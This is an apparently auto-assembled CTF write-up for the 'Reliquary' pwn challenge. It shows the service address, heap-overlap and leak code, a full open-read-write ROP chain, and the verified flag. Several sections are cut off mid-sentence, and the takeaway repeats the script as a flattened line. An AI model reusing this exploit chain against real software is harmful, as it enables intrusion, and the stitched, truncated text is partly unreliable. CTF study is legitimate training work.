# Reliquary

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver

## Objective
Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category metadata: Unavailable. Provided Resources: - A local challenge directory containing `reliquary`, `libc.so.6`, and `ld-linux-x86-64.so.2`. - Remote TCP service at `20.207.193.56:9101`. - `exploit.py` was created and iteratively modified in the local working directory. The full final 

## Triage & Recon
Analyzed provided PWN artifacts.

## Core Approach
Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.

## Key Steps
1. BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: S
2. Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working 
3. Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc
4. Allocator overlap: forge(1, b"A") discard(0) forge(16, p64(0) + p64(48))
5. PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0

## Solve Script / Commands
```python
# Allocator overlap
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))

# PIE leak
leak = inspect(0, 48)
meta_ptr = u64(leak[16:24])
pie = meta_ptr - 0x40e0

# libc leak
read_got = pie + 0x3fb8
read_addr = u64(readmem(read_got, 8))
libc.address = read_addr - libc.symbols["read"]

# Final ROP syscall sequence
q(G["ret"])
q(G["pop_rax"], 257)                    # openat
q(G["pop_rdi"], (-100) & 0xffffffffffffffff)
q(G["pop_rsi"], path_addr)
q(G["pop_rdx_r12"], 0, 0)
q(G["syscall"])
q(G["rax_to_rdi"])                    # returned file descriptor -> rdi
q(G["pop_rax"], 0)                     # read
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 1)                     # write
q(G["pop_rdi"], 1)
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 60)                    # exit
q(G["pop_rdi"], 0)
q(G["syscall"])
```

## Verified Flag
```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

## Takeaway
q(G["ret"]) q(G["pop_rax"], 257)                    # openat q(G["pop_rdi"], (-100) & 0xffffffffffffffff) q(G["pop_rsi"], path_addr) q(G["pop_rdx_r12"], 0, 0) q(G["syscall"]) q(G["rax_to_rdi"])                    # returned file descriptor -> rdi q(G["pop_rax"], 0)                     # read q(G["pop_rsi"], buf_addr) q(G["pop_rdx_r12"], 4096, 0) q(G["syscall"]) q(G["pop_rax"], 1)                     # write q(G["pop_rdi"], 1) q(G["pop_rsi"], buf_addr) q(G["pop_rdx_r12"], 4096, 0) q(G["syscall"]) q(G["pop_rax"], 60)                    # exit q(G["pop_rdi"], 0) q(G["syscall"]) text BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a} ``` Evidence: `Pasted text(20261227-013122).txt` contains the fin
